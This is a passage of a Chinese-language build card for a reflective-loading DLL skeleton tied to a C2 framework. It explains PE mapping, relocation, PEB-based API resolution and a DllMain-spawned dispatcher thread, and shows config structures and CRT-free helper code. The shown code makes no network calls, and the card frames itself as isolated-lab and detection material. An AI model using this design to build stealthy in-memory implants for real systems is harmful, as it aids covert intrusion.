# 自研 UDRL 导出骨架（R-C2X-92）

语言/运行时：C++17（MSVC 19.3x x64，`/LD` 生成 DLL） ｜ 平台与架构：Windows 10/11 x64 ｜ 依赖与版本：Windows SDK 10.0.22621、`kernel32.lib`、MSVC 19.3x（VS 2022 x64 工具集，实际版本以 `cl` 输出为准） ｜ 前提与权限：仅自有许可代码与本地隔离靶场；自备加载器演示，普通用户权限；已启用 Sysmon 7 采集 ｜ 动作：自导出 `ReflectiveLoader` → `__ImageBase` 取自身基址 → 校验 DOS/NT 头 → `VirtualAlloc` 展开映像并复制节 → `.reloc` 重定位 → 导入表解析 → 节保护 → 调用 `DllMain(DLL_PROCESS_ATTACH)` → `CreateThread(Dispatcher)` ｜ 占位符：`<C2_HOST>`、`<C2_PORT>`、`<SLEEP_MS>`、`<JITTER>` ｜ 证据状态：文档核对

## 用途与边界

本卡是 R-C2X-92 的完整可构建 C++17 DLL 单文件骨架，源文件保存为 `udrl_skeleton.cpp`（UTF-8 无 BOM）。它演示用户态反射加载（UDRL，Userland Reflective DLL Loading）的核心步骤链：导出函数 `ReflectiveLoader` 在内存中取自身基址，校验 `IMAGE_DOS_HEADER`/`IMAGE_NT_HEADERS64`，按节表 `VirtualAlloc` 展开新映像并复制节数据，处理 `.reloc` 基址重定位与导入表（`LoadLibraryA`/`GetProcAddress`），恢复各节页保护，最后把映射后的入口当作 `DllMain(hInstance, DLL_PROCESS_ATTACH, nullptr)` 调用；`DllMain` 在 `DLL_PROCESS_ATTACH` 分支创建线程进入 `Dispatcher()`，当前骨架只在 `Dispatcher()` 中按抖动参数休眠并写 JSON Lines 日志，不发起网络通信。用途是在自有隔离靶场与自备加载器中理解该机制的组成、运行条件、失败分支与检测观测，而不是提供可用的 C2 实现。

边界条件：

- 只使用自有许可代码、自建测试目录与自备加载器；加载器、宿主进程与测试 DLL 均由测试方在隔离机自建，测试结束后删除编译产物与日志，不向系统目录或第三方软件目录写入。
- 不提供真实 C2 域名、公网 IP、令牌、凭据或密钥；`Dispatcher()` 不建立网络连接、不读取任务、不执行命令、不持久化、不修改注册表或服务。占位符默认值仅用于本机回环与隔离靶场。
- 不伪造或冒用代码签名，不针对第三方软件投毒，不分发编译产物或样本二进制；仓库只保留本 Markdown 与可复制的源码文本。
- 反射加载的入口与映射后的新映像均须遵守 x64 ABI；本卡按 MSVC x64 编译，源码在映射路径上不依赖 CRT 初始化，所有 Win32 API 通过 PEB 解析后以函数指针调用。
- 机制与检测观测见 [进程注入家族：机制与源码拆解](../../../../检测响应/内存与执行环境/进程注入家族/机制与源码拆解.md) 第 4 节与 [进程注入家族：检测映射](../../../../检测响应/内存与执行环境/进程注入家族/检测映射.md)；与 [ReflectiveDLLInjection 反射加载器拆解注释](../../../../检测响应/内存与执行环境/进程注入家族/拆解注释/ReflectiveDLLInjection-反射加载器.md)、[T1620 与 T1106 反射加载和本机 API 执行注释](../../../../检测响应/内存驻留与进程执行/T1620-T1106-反射加载与本机API执行注释.md) 对照阅读。配置注入、日志与退出码按 [代码卡组装公共约定](../../../../../项目文档/代码卡组装/公共约定.md)（R-C2X-D02）；卡头与收尾格式按 [数据契约](../../../../../项目文档/数据契约.md)「代码卡」；写法与注释按 [写作规范](../../../../../项目文档/写作规范.md)。

### 调用链关键约定与易错点

1. **导出入口与源映像基址**。`extern "C" __declspec(dllexport) ULONG_PTR WINAPI ReflectiveLoader(LPVOID lpParameter)` 写入 PE 导出表，名称为未修饰的 `ReflectiveLoader`，自备加载器可在原始 DLL 的导出目录中按名称或哈希定位；该字符串也会出现在文件与内存镜像的导出名称表里，是静态检测线索。`ReflectiveLoad()` 用链接器伪符号 `__ImageBase` 的地址作为源映像基址，再用 `e_lfanew` 取 `IMAGE_NT_HEADERS64`；注意源基址不是 `VirtualAlloc` 返回的新基址，复制节与重定位都必须区分两者。自备加载器须把原始 DLL 按映像布局（头与节按 `SectionAlignment` 对齐）暂存到内存并保证源代码可执行；本骨架不从磁盘读取自身，也不实现把任意文件布局转换成映像布局的映射器。
2. **PE 头校验**。依次检查 `IMAGE_DOS_SIGNATURE`（`0x5A4D`）、`e_lfanew` 合理范围、`IMAGE_NT_SIGNATURE`（`PE\0\0`）、`FileHeader.Machine == IMAGE_FILE_MACHINE_AMD64`、`OptionalHeader.Magic == IMAGE_NT_OPTIONAL_HDR64_MAGIC`（`0x20B`）、节数 1–96、`SizeOfImage` 非零且不超过 128 MiB、`SizeOfHeaders ≤ SizeOfImage`、`SectionAlignment` 为不小于 4096 的 2 的幂、节表不越过 `SizeOfHeaders`、各节 `VirtualAddress + max(VirtualSize, SizeOfRawData)` 不越过 `SizeOfImage`；同时要求 `.reloc` 与导入目录存在且在映像范围内。任一失败返回 0 并由 `UdrlLastResult()` 给出 D02 分类码，不修改内存。
3. **展开映像与节复制**。`VirtualAlloc(nullptr, SizeOfImage, MEM_RESERVE | MEM_COMMIT, PAGE_READWRITE)` 申请新映像，先把 `SizeOfHeaders` 字节的头复制到新基址，再按节表把源基址 `VirtualAddress` 处的 `min(VirtualSize, SizeOfRawData)` 字节复制到新基址同偏移；`.bss` 等 `SizeOfRawData` 为 0 的区域保持 `VirtualAlloc` 的零填充。源与目标都按映像布局定位，不使用 `PointerToRawData`；若自备加载器把未对齐的原始文件直接当映像传入，头部与节数据会错位，这是最常见的复现失败原因。
4. **`.reloc` 与导入表顺序**。复制完成后先遍历 `.reloc` 目录，仅接受 `IMAGE_REL_BASED_DIR64`（10）与用于对齐填充的 `IMAGE_REL_BASED_ABSOLUTE`（0），其他类型按 `E_VERIFY` 拒绝；对每个重定位槽写入 `原值 + (newBase - oldBase)`，并要求槽在映像内且 8 字节对齐。随后遍历导入描述符：按模块名调用 `LoadLibraryA`，按 `OriginalFirstThunk`（为空时退化为 `FirstThunk`）读取名称或序号，用 `GetProcAddress` 解析后写入 `FirstThunk` 指向的 IAT；所有 RVA 与字符串都在写入前做映像边界校验。重定位必须在调用映射后代码之前完成，导入解析必须在 `DllMain`/导出调用之前完成。
5. **节保护、指令缓存与无 CRT 约束**。解析完成后按节 `Characteristics` 调用 `VirtualProtect`：含 `MEM_EXECUTE` 的节映射为 `PAGE_EXECUTE_READ`/`PAGE_EXECUTE_READWRITE`，可写数据节为 `PAGE_READWRITE`，只读节为 `PAGE_READONLY`，头页设为 `PAGE_READONLY`；调用 `FlushInstructionCache` 刷新新映像代码页。映射后的新映像没有执行 CRT 初始化，因此本卡在映射路径上不使用 `std::string`、`new`、`printf`、`memcpy`/`memset` 等可能经由 CRT 的函数，改为自写字节循环与 Win32 API 函数指针；构建命令用 `/GS- /GR- /guard:cf-` 关闭栈 cookie、RTTI 与 CFG 检查，避免未初始化 CRT 时的隐式依赖。启用 ACG、CIG、Block Non-Microsoft DLLs 或强制 CFG 的进程可能令 `VirtualAlloc`/`VirtualProtect`/`LoadLibraryA` 失败，须在异常分支中判断并清理。
6. **`DllMain` 中的 `CreateThread` 与加载器锁**。本卡按任务要求让 `DllMain` 在 `fdwReason == DLL_PROCESS_ATTACH` 时直接调用 `CreateThread(..., DispatcherThreadProc, ...)` 并进入 `Dispatcher()`；Microsoft 的 DLL 最佳实践指出 `DllMain` 持有加载器锁期间创建线程、等待对象或调用 `LoadLibrary` 可能死锁或崩溃。为控制风险，`DllMain` 不解析配置、不写日志、不加载模块、不等待线程，只解析 API 表、保存 `hInstance`、创建线程并关闭线程句柄；配置合并与日志都在新线程 `Dispatcher()` 内执行。生产形态应把工作推迟到 `LoadLibrary` 返回之后导出的普通函数，本卡保留该调用形态是为复现与观测“线程起始地址不在已加载模块”的线索，不代表推荐做法。
7. **配置结构、导出符号与 `#pragma comment`**。`UDRL_CONFIG` 固定为 `magic`、`sleep_ms`、`jitter`、`host[64]`、`port`、`uri[64]`，在 x64 下偏移分别为 `0`、`4`、`8`、`12`、`76`、`78`，`sizeof` 为 144，末尾 2 字节填充；只读全局常量导出为 `g_udrlConfig`，loader 既可通过导出表名 `g_udrlConfig` 取地址，也可从基址按偏移读取。`#pragma comment(lib, "kernel32.lib")` 把系统导入库交给链接器；导出由 `__declspec(dllexport)` 完成，若改用 `#pragma comment(linker, "/EXPORT:ReflectiveLoader")` 或 `.def` 文件则不要与 `dllexport` 重复声明，否则会出现重复导出告警或符号冲突。运行期合并顺序为 `lpParameter` 覆盖结构 > 环境变量 `CSKF_*` > JSON 配置字段 > 只读全局常量；`uri` 在本骨架中不单独提供占位符，保持 `CSKF_URI_DEFAULT` 的 `/api/v1`。
8. **API 解析不依赖源 IAT**。为使 `ReflectiveLoader` 能在未解析导入的源映像中执行，本卡在 `ResolveAllApis()` 中从 `gs:[0x60]` 读取 PEB，遍历 `InMemoryOrderModuleList` 找到 `kernel32.dll` 与 `kernel32` 转发目标模块（如 `KERNELBASE.dll`），自行解析导出表并保存函数指针到 `g_api`；不调用源 IAT 中的 `LoadLibraryA`/`GetProcAddress` 来解析自身所需 API。只有解析“目标映像”的导入表时才调用 `g_api.LoadLibraryA`/`g_api.GetProcAddress`。映射新映像后须把 `g_api` 与已解析配置复制到新映像的数据区，因为新映像的全局变量是独立副本。

## 配置、占位符与日志

占位符按 D02 第 2 节，只用本卡清单行列出的四项；配置值最终合并进 `UDRL_CONFIG` 并校验后再写入运行状态：

| 占位符 | 类型与默认值（D02） | 取值范围（本卡结构体约束） | JSON 字段 | 环境变量 | 编译期宏 | 本卡用途 |
| --- | --- | --- | --- | --- | --- | --- |
| `<C2_HOST>` | host，默认 `127.0.0.1` | 1–63 字符（`host[64]` 含 NUL）；仅 `[A-Za-z0-9.-]`，首尾不能为 `.`/`-`，不含协议、端口与路径；靶场用回环或私网 | `c2_host` | `CSKF_C2_HOST` | `CSKF_C2_HOST_DEFAULT` | 写入 `UDRL_CONFIG.host`，供后续调度器/通道读取；本骨架仅记录摘要 |
| `<C2_PORT>` | uint16，默认 `8443` | 1–65535；0 非法 | `c2_port` | `CSKF_C2_PORT` | `CSKF_C2_PORT_DEFAULT` | 写入 `UDRL_CONFIG.port` |
| `<SLEEP_MS>` | uint32，默认 `60000`（本卡扩展，单位毫秒，对应调度休眠基准） | 100–86400000；上限 24 小时 | `sleep_ms` | `CSKF_SLEEP_MS` | `CSKF_SLEEP_MS_DEFAULT` | 写入 `UDRL_CONFIG.sleep_ms`，`Dispatcher()` 计算抖动等待 |
| `<JITTER>` | int，默认 `20`（D02 `jitter`） | 0–90，单位百分比；上限 90 保证下界不低于 10% | `jitter` | `CSKF_JITTER` | `CSKF_JITTER_DEFAULT` | 写入 `UDRL_CONFIG.jitter`，`Dispatcher()` 取 `100 ± jitter` 百分比 |

四层注入优先级从高到低：`lpParameter` 指向的 `UDRL_CONFIG` 覆盖结构（对应命令行层；loader 须保证指针可读且 `magic` 为 `kUdrlMagic`）> 环境变量 `CSKF_*` > JSON 配置文件字段 > 编译期默认宏 `CSKF_*_DEFAULT`（最终落在只读全局 `g_udrlConfig`）。DLL 没有独立命令行，配置文件路径沿用 D02 的配置入口规则：环境变量 `CSKF_CONFIG` 指定时读取该路径（显式指定但不存在或不可读按 `E_ARG` 退出 1），未指定时尝试默认 `./cskf.json`（不存在则跳过文件层）；配置文件上限 1 MiB、UTF-8 无 BOM、顶层为扁平 JSON 对象，未知字段跳过，已知字段重复、类型不符或语法错误按 `E_JSON`/`E_VERIFY` 返回 3。环境变量数字按十进制解析，解析失败按 `E_VERIFY` 返回 3；字段值非法（如端口 0、host 含 `/`）按 `E_ARG` 返回 1。`uri` 保持编译宏 `CSKF_URI_DEFAULT`（默认 `/api/v1`），JSON 示例不提供 `uri` 字段。

隔离靶场 `cskf.json` 示例（仅本卡四个字段，合法 JSON，可复制后用 `jq -e .` 校验；测试后删除，不提交入库）：

```json
{
  "c2_host": "127.0.0.1",
  "c2_port": 8443,
  "sleep_ms": 60000,
  "jitter": 20
}
```
条件：仅在隔离靶场临时目录使用；只填回环或私网占位值，不写真实域名、公网 IP、令牌与凭据；显式 `CSKF_CONFIG` 指向不存在的文件时加载失败。
检测/噪声：读取配置文件不产生目标侧网络或注册表改动；`config.loaded` 只记录合并后的 `host`、`port`、`sleep_ms`、`jitter` 摘要，不打印原始 JSON 文本、堆地址或令牌。

`stderr` 日志按 D02 第 4 节输出 JSON Lines，不新增扩展字段：固定字段 `ts`（RFC 3339 UTC 毫秒带 `Z`）、`level`、`component`（固定 `udrl`）、`event`、`session_id`（空串）、`task_id`（空串）、`rc`（0–4）、`msg`（单行 ≤256 字节），可选 `err`、`bytes`。事件名：`loader.begin`、`config.loaded`、`image.header`、`image.mapped`、`reloc.applied`、`imports.resolved`、`image.protected`、`loader.done`、`loader.fail`、`dll.fail`、`dispatcher.start`、`dispatcher.tick`、`dispatcher.exit`。

一条虚构的成功流程日志示例（时间戳为示意值，不是实测输出；重定向到仅当前用户可读写的受控文件，用完删除）：

```jsonl
{"ts":"2026-12-22T08:00:00.123Z","level":"INFO","component":"udrl","event":"loader.begin","session_id":"","task_id":"","rc":0,"msg":"ReflectiveLoader entered"}
{"ts":"2026-12-22T08:00:00.124Z","level":"INFO","component":"udrl","event":"config.loaded","session_id":"","task_id":"","rc":0,"msg":"host=127.0.0.1 port=8443 sleep_ms=60000 jitter=20"}
{"ts":"2026-12-22T08:00:00.125Z","level":"INFO","component":"udrl","event":"image.header","session_id":"","task_id":"","rc":0,"msg":"source PE header validated","bytes":167936}
{"ts":"2026-12-22T08:00:00.126Z","level":"INFO","component":"udrl","event":"image.mapped","session_id":"","task_id":"","rc":0,"msg":"image mapped and sections copied","bytes":167936}
{"ts":"2026-12-22T08:00:00.127Z","level":"INFO","component":"udrl","event":"reloc.applied","session_id":"","task_id":"","rc":0,"msg":"base relocations applied"}
{"ts":"2026-12-22T08:00:00.128Z","level":"INFO","component":"udrl","event":"imports.resolved","session_id":"","task_id":"","rc":0,"msg":"import descriptors resolved"}
{"ts":"2026-12-22T08:00:00.129Z","level":"INFO","component":"udrl","event":"image.protected","session_id":"","task_id":"","rc":0,"msg":"section protections applied","bytes":167936}
{"ts":"2026-12-22T08:00:00.130Z","level":"INFO","component":"udrl","event":"dispatcher.start","session_id":"","task_id":"","rc":0,"msg":"dispatcher started: host=127.0.0.1 port=8443 sleep_ms=60000 jitter=20"}
{"ts":"2026-12-22T08:00:00.131Z","level":"INFO","component":"udrl","event":"loader.done","session_id":"","task_id":"","rc":0,"msg":"reflective image loaded","bytes":167936}
```
条件：仅在已授权隔离靶场运行；`stderr` 由调用方重定向到受控文件，日志不提交入库，每行一个完整 JSON 对象，可用 `jq -c .` 校验。
检测/噪声：日志为本 DLL 自产记录，不是系统遥测；`msg` 只含阶段、配置摘要与结果，不含模块内绝对地址、令牌或真实主机信息；`Dispatcher` 每个休眠周期追加 `dispatcher.tick`，长时间运行会持续增长日志，测试时用短 `<SLEEP_MS>` 并限制文件大小。

| 结果码 | 短码 | 触发场景（`UdrlLastResult()`/`UdrlLastErrorText()` 返回） |
| --- | --- | --- |
| 0 | `E_OK` | `ReflectiveLoad` 完成映射、重定位、导入解析、节保护并成功调用 `DllMain(DLL_PROCESS_ATTACH)`；`ReflectiveLoader` 返回非零新基址 |
| 1 | `E_ARG` / `E_NOT_FOUND` | `lpParameter` 覆盖结构或配置字段非法：`sleep_ms`/`jitter` 越界、`c2_port` 为 0、host/uri 格式不合法；`CSKF_CONFIG` 显式路径不存在或不可读；环境变量过长 |
| 2 | `E_INTERNAL` | PEB 中未找到 `kernel32.dll` 或导出缺失；`VirtualAlloc` 非权限失败；`CreateThread` 失败（写入 `g_state.rc` 并返回 FALSE）；`DllMain` 中 API 表解析失败 |
| 3 | `E_VERIFY` / `E_JSON` | JSON 语法错误、BOM、非 UTF-8、重复键、未知字段类型不支持（`E_JSON`）；配置 `magic` 不符、环境变量数字解析失败（`E_VERIFY`）；PE 头/节表/目录校验失败、缺少 `.reloc`/导入目录、重定位类型不支持或越界、导入模块/函数解析失败、入口点非法（`E_VERIFY`） |
| 4 | `E_PERM` | `VirtualAlloc`/`VirtualProtect` 返回访问拒绝（如 ACG/CFG/缓解策略拦截）；配置文件读取被拒；`LoadLibraryA` 解析导入模块返回 `ERROR_ACCESS_DENIED` |

构建：`cl /nologo /LD /std:c++17 /utf-8 /W3 /O2 /GS- /GR- /guard:cf- /DYNAMICBASE /D_CRT_SECURE_NO_WARNINGS /DCSKF_C2_HOST_DEFAULT=\"127.0.0.1\" /DCSKF_C2_PORT_DEFAULT=8443 /DCSKF_SLEEP_MS_DEFAULT=60000 /DCSKF_JITTER_DEFAULT=20 udrl_skeleton.cpp /Fe:udrl_skeleton.dll /link /INCREMENTAL:NO /DYNAMICBASE /FIXED:NO`（MSVC 19.3x + Windows SDK 10.0.22621；输出 `udrl_skeleton.dll`，仅产出源码不提交二进制）。
校验：`dumpbin /exports udrl_skeleton.dll | findstr /C:"ReflectiveLoader" /C:"g_udrlConfig" /C:"UdrlLastResult" && dumpbin /headers udrl_skeleton.dll | findstr /C:"DLL" /C:"RELOCS_STRIPPED" && jq -e . cskf.json >/dev/null`（核对导出表、DLL 属性、重定位未被剥离与配置 JSON 合法性；在隔离机用自备加载器调用 `ReflectiveLoader` 后，通过 `UdrlLastResult()` 为 0 与新基址非零判定成功）。

## 代码单元

源码按职责分为 16 段，下方每段依次给出解析、代码块与条件/检测说明；各段按源码顺序拼合（去掉各块首行段标注注释）即得 `udrl_skeleton.cpp`。映射路径不使用 CRT 函数，日志以 `stderr` JSON Lines 输出。

### 1. 文件头、导出符号、配置结构、只读全局配置与状态块

本段给出 `udrl_skeleton.cpp` 的编译前提、导出符号声明、`#pragma comment` 说明、固定布局的 `UDRL_CONFIG`（含偏移静态断言）、只读全局常量 `g_udrlConfig` 与运行状态块 `g_state`。所有配置默认值只来自编译期宏且为回环/私网示例；本段不执行任何系统调用。

```cpp
// udrl_skeleton.cpp 第 1/16 段：文件头、导出符号、配置结构、只读全局配置与状态块
// udrl_skeleton.cpp —— R-C2X-92 自研 UDRL 导出骨架（仅自有许可代码与隔离靶场）
// 用途：导出 ReflectiveLoader，在内存中校验自身 PE 头、按节表展开映像、处理 .reloc 与导入表、
//       切换节保护并调用 DllMain(DLL_PROCESS_ATTACH)；DllMain 分支 CreateThread 进入 Dispatcher()。
// 输入：lpParameter 可指向 UDRL_CONFIG 覆盖结构；另读取 CSKF_* 环境变量与 ./cskf.json；
//       编译期默认值由 CSKF_*_DEFAULT 宏注入；只读全局配置导出为 g_udrlConfig。
// 依赖：Windows SDK 10.0.22621、kernel32.lib、MSVC 19.3x x64；映射路径不使用 CRT 函数。
// 输出：stderr JSON Lines 日志（D02 第 4 节）；ReflectiveLoader 返回新映像基址，失败返回 0。
// 边界：不建立网络连接、不持久化、不执行命令；不写真实地址、令牌、凭据与密钥。
#define WIN32_LEAN_AND_MEAN
#define NOMINMAX
#ifndef _WIN32_WINNT
#define _WIN32_WINNT 0x0A00  // Windows 10/11 x64 目标；PEB/结构定义按此版本
#endif
#include <windows.h>
#include <winternl.h>
#include <intrin.h>          // __readgsqword：读取当前线程 PEB 指针
#include <stddef.h>          // offsetof：结构布局静态断言

// #pragma comment 说明：
// 1) lib：把 kernel32.lib 自动交给链接器，构建命令无需再写 /link kernel32.lib；
// 2) 导出：本文件用 extern "C" __declspec(dllexport) 写入 PE 导出表；若不用 dllexport，
//    可改为 #pragma comment(linker, "/EXPORT:ReflectiveLoader") 或 .def 文件，二选一，不重复；
// 3) 数据导出：g_udrlConfig 由 dllexport 保持外部链接，loader 可按导出名或基址偏移定位。
#pragma comment(lib, "kernel32.lib")

// 链接器伪符号：其地址等于当前映像基址（源映像，不是后续 VirtualAlloc 的新基址）。
extern "C" IMAGE_DOS_HEADER __ImageBase;

// 配置魔数：内存字节依次为 'U','D','R','L'（0x55,0x44,0x52,0x4C），小端 DWORD 为 0x4C525544。
constexpr DWORD kUdrlMagic = 0x4C525544u;
// 映像与循环上限：防止损坏头部触发超大分配或超长遍历。
constexpr DWORD kMaxImageSize = 128u * 1024u * 1024u;  // 128 MiB 映像上限
constexpr WORD kMaxSections = 96;                      // 节表数量上限
constexpr DWORD kMaxConfigBytes = 1024u * 1024u;       // D02 配置上限 1 MiB
constexpr DWORD kHostBuf = 64;                         // 与 host[64] 一致，含结尾 NUL
constexpr DWORD kUriBuf = 64;                          // 与 uri[64] 一致
constexpr DWORD kSleepMinMs = 100u;                    // 休眠下限 100 ms，避免忙等
constexpr DWORD kSleepMaxMs = 86400000u;               // 休眠上限 24 小时
constexpr DWORD kMaxJitter = 90u;                      // D02 抖动上限 90%，下界不低于 10%

// 卡内配置结构：字段顺序与宽度固定；loader 可按偏移读取，也可通过导出符号 g_udrlConfig 定位。
// 偏移：magic=0, sleep_ms=4, jitter=8, host=12..75, port=76..77, uri=78..141，末尾填充到 144。
struct UDRL_CONFIG {
    DWORD magic;      // 必须为 kUdrlMagic；拒绝布局不符或未初始化配置
    DWORD sleep_ms;   // 调度线程休眠基准，单位毫秒
    DWORD jitter;     // 抖动百分比 0–90；实际等待 = sleep_ms x (100 ± jitter)/100
    CHAR host[64];    // 回环/私网地址或域名，NUL 结尾，最长 63 字符
    WORD port;        // 1–65535；0 非法
    CHAR uri[64];     // 以 / 开头的路径前缀，默认 /api/v1，NUL 结尾，最长 63 字符
};
// 编译期断言：确认结构布局与清单行一致，避免不同工具集填充差异导致 loader 读错偏移。
static_assert(offsetof(UDRL_CONFIG, magic) == 0, "UDRL_CONFIG.magic offset");
static_assert(offsetof(UDRL_CONFIG, sleep_ms) == 4, "UDRL_CONFIG.sleep_ms offset");
static_assert(offsetof(UDRL_CONFIG, jitter) == 8, "UDRL_CONFIG.jitter offset");
static_assert(offsetof(UDRL_CONFIG, host) == 12, "UDRL_CONFIG.host offset");
static_assert(offsetof(UDRL_CONFIG, port) == 76, "UDRL_CONFIG.port offset");
static_assert(offsetof(UDRL_CONFIG, uri) == 78, "UDRL_CONFIG.uri offset");
static_assert(sizeof(UDRL_CONFIG) == 144, "UDRL_CONFIG size");

// 占位符编译期默认层（D02 第 2.1 节第 4 层）：仅隔离靶场值，可用 /D 覆盖。
#ifndef CSKF_C2_HOST_DEFAULT
#define CSKF_C2_HOST_DEFAULT "127.0.0.1"     // 回环地址，不得写真实域名或公网地址
#endif
#ifndef CSKF_C2_PORT_DEFAULT
#define CSKF_C2_PORT_DEFAULT 8443            // 非特权高位端口示例
#endif
#ifndef CSKF_SLEEP_MS_DEFAULT
#define CSKF_SLEEP_MS_DEFAULT 60000          // 60 秒，单位毫秒
#endif
#ifndef CSKF_JITTER_DEFAULT
#define CSKF_JITTER_DEFAULT 20               // 20% 抖动
#endif
#ifndef CSKF_URI_DEFAULT
#define CSKF_URI_DEFAULT "/api/v1"           // 与 D02 默认路径前缀一致
#endif

// 只读全局配置：位于 .rdata，导出符号名 g_udrlConfig；loader 可解析导出表或按基址偏移读取。
// 不在此处放真实地址、令牌或密钥；占位符只经上述编译宏在构建时注入。
extern "C" {
__declspec(dllexport) extern const UDRL_CONFIG g_udrlConfig = {
    kUdrlMagic,
    CSKF_SLEEP_MS_DEFAULT,
    CSKF_JITTER_DEFAULT,
    CSKF_C2_HOST_DEFAULT,
    (WORD)CSKF_C2_PORT_DEFAULT,
    CSKF_URI_DEFAULT
};
}

// 运行时状态块：源映像与新映像各有一份；映射后把已解析配置与 API 表复制到新映像副本。
struct UDRL_STATE {
    volatile LONG initialized;  // 0=未开始, 1=进行中, 2=完成；防止重复进入
    volatile LONG stop;         // 非 0 通知 Dispatcher 退出；PROCESS_DETACH 时置 1
    DWORD rc;                   // 最近一次结果码 0–4（D02 第 5.1 节）
    CHAR err[160];              // 错误短码: 说明，供 UdrlLastErrorText 导出返回
    UDRL_CONFIG cfg;            // 四层合并并校验后的配置副本
    DWORD thread_id;            // DllMain 创建的 Dispatcher 线程 ID
    HMODULE host_module;        // DllMain 的 hInstance；手动调用时为映射后新基址
};
// 全局状态零初始化；位于源/新映像的可写数据区，不依赖 CRT 初始化。
UDRL_STATE g_state = {};
```
条件：见卡头前提；本段另需以 MSVC 19.3x x64 与 Windows SDK 10.0.22621 编译，仅作为自有 DLL 源码使用；`udrl_skeleton.dll` 与 `CSKF_*_DEFAULT` 宏在编译期确定。
检测/噪声：无独立行为，随主流程（配置合并、映像映射与调度线程）触发；本段只包含静态声明与静态数据，不产生文件、进程、线程或网络事件。

### 2. 无 CRT 的字符串、内存与错误状态辅助

本段实现映射路径可安全调用的基础辅助：`ZeroBytes`/`CopyBytes` 替代 `memset`/`memcpy`，`StrLenA`、`BoundedLen`、`StrCpyBounded`、`StrEqA`、`StrEqNoCaseA`、`WcsEqAscii` 处理固定缓冲与 PEB 宽字符模块名，`SetStatus`/`ClearStatus` 把 D02 结果码与 `短码: 说明` 写入 `g_state`。这些函数不访问文件、网络或注册表。

```cpp
// udrl_skeleton.cpp 第 2/16 段：无 CRT 的字符串、内存与错误状态辅助
// 以下函数不调用 CRT，保证映射后的新映像在 CRT 未初始化时也能执行。

// ZeroBytes：逐字节清零，替代 memset；目的区必须有效，长度由调用方按已校验映像范围给出。
static void ZeroBytes(void* dst, SIZE_T len) {
    BYTE* p = (BYTE*)dst;
    for (SIZE_T i = 0; i < len; ++i) p[i] = 0;
}

// CopyBytes：逐字节复制，替代 memcpy；调用方需保证源与目的不重叠且范围有效。
static void CopyBytes(void* dst, const void* src, SIZE_T len) {
    BYTE* d = (BYTE*)dst;
    const BYTE* s = (const BYTE*)src;
    for (SIZE_T i = 0; i < len; ++i) d[i] = s[i];
}

// StrLenA：返回 NUL 结尾 ASCII/UTF-8 字节串长度；空指针返回 0。
static SIZE_T StrLenA(const CHAR* s) {
    if (!s) return 0;
    SIZE_T n = 0;
    while (s[n] != '\0') ++n;
    return n;
}

// BoundedLen：在 cap 字节内查找 NUL，返回不含 NUL 的长度；未找到返回 cap（未终止）。
// 用于校验 host[64]/uri[64] 是否在容量内终止，避免越界读取。
static SIZE_T BoundedLen(const CHAR* s, SIZE_T cap) {
    for (SIZE_T i = 0; i < cap; ++i) {
        if (s[i] == '\0') return i;
    }
    return cap;
}

// StrCpyBounded：复制必须以 NUL 结尾且长度小于 cap 的字符串；截断或参数非法返回 FALSE。
static BOOL StrCpyBounded(CHAR* dst, SIZE_T cap, const CHAR* src) {
    if (!dst || !src || cap == 0) return FALSE;
    SIZE_T n = BoundedLen(src, cap);          // 仅在 cap 范围内寻找终止符
    if (n >= cap) return FALSE;               // cap 内没有 NUL：来源过长或未终止
    CopyBytes(dst, src, n + 1);               // 连同结尾 NUL 一起复制
    return TRUE;
}

// StrEqA：逐字节比较两个 NUL 结尾字符串；两者为同一指针时视为相等。
static BOOL StrEqA(const CHAR* a, const CHAR* b) {
    if (a == b) return TRUE;
    if (!a || !b) return FALSE;
    while (*a && *b) {
        if (*a != *b) return FALSE;           // 任一位置不同立即失败
        ++a; ++b;
    }
    return *a == *b;                          // 必须同时到达 NUL 结尾
}

// LowerAscii：仅把 'A'-'Z' 转小写；配置字段与 DLL 名均为 ASCII，无需 CRT 区域设置。
static CHAR LowerAscii(CHAR c) {
    return (c >= 'A' && c <= 'Z') ? (CHAR)(c - 'A' + 'a') : c;
}

// StrEqNoCaseA：ASCII 大小写不敏感比较，用于 PEB 模块名与字段检查。
static BOOL StrEqNoCaseA(const CHAR* a, const CHAR* b) {
    if (a == b) return TRUE;
    if (!a || !b) return FALSE;
    while (*a && *b) {
        if (LowerAscii(*a) != LowerAscii(*b)) return FALSE;
        ++a; ++b;
    }
    return *a == *b;
}

// WcsEqAscii：比较 UTF-16 缓冲区与 ASCII 字面量（忽略大小写）；
// wchars 为 UTF-16 字符数（Length/2），要求每个宽字符都在 ASCII 范围且长度一致。
static BOOL WcsEqAscii(const WCHAR* w, SIZE_T wchars, const CHAR* ascii) {
    if (!w || !ascii) return FALSE;
    for (SIZE_T i = 0; i < wchars; ++i) {
        if (w[i] > 0x7F) return FALSE;                    // 非 ASCII 字符不可能匹配 ASCII 名
        if (ascii[i] == '\0') return FALSE;              // 宽字符串比 ASCII 名更长
        if (LowerAscii((CHAR)w[i]) != LowerAscii(ascii[i])) return FALSE;
    }
    return ascii[wchars] == '\0';                         // ASCII 名必须恰好在同一位置结束
}

// SetStatus：记录 D02 退出码分类与 "短码: 说明" 文本；源映像与新映像各自写入自己的 g_state。
static void SetStatus(DWORD rc, const CHAR* shortCode, const CHAR* detail) {
    g_state.rc = rc;
    g_state.err[0] = '\0';
    SIZE_T pos = 0;
    const CHAR* parts[2] = { shortCode, detail };        // 固定两段：短码与说明
    for (int p = 0; p < 2; ++p) {
        const CHAR* s = parts[p];
        if (!s || !*s) continue;                          // 空段跳过
        if (p == 1) {                                     // 短码与说明之间插入 ": "
            if (pos + 2 < sizeof(g_state.err)) {
                g_state.err[pos++] = ':';
                g_state.err[pos++] = ' ';
            }
        }
        while (*s && pos + 1 < sizeof(g_state.err)) g_state.err[pos++] = *s++;
    }
    g_state.err[pos] = '\0';                              // 始终终止，供导出函数返回
}

// ClearStatus：成功路径清除旧错误短码与说明，使 rc=0 与 D02 E_OK 对应。
static void ClearStatus(void) {
    g_state.rc = 0;
    g_state.err[0] = '\0';
}
```
条件：见卡头前提；本段仅提供纯内存辅助，不要求参数指向系统对象；所有边界由调用方在传入前校验。
检测/噪声：无独立行为，随主流程（PEB 解析、配置校验、映射与日志）触发；不产生系统遥测事件。

### 3. PEB 遍历与导出表/转发器解析

